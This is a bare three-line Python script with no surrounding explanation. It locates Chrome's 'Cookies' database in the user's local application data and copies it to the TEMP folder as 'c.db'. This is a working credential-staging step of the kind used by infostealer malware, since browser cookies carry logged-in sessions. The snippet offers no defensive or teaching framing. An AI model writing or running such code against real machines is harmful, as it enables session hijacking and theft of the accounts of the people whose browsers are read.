import os, shutil
src = os.path.join(os.environ['LOCALAPPDATA'], 'Google', 'Chrome', 'User Data', 'Default', 'Network', 'Cookies')
shutil.copy(src, os.path.join(os.environ['TEMP'], 'c.db'))
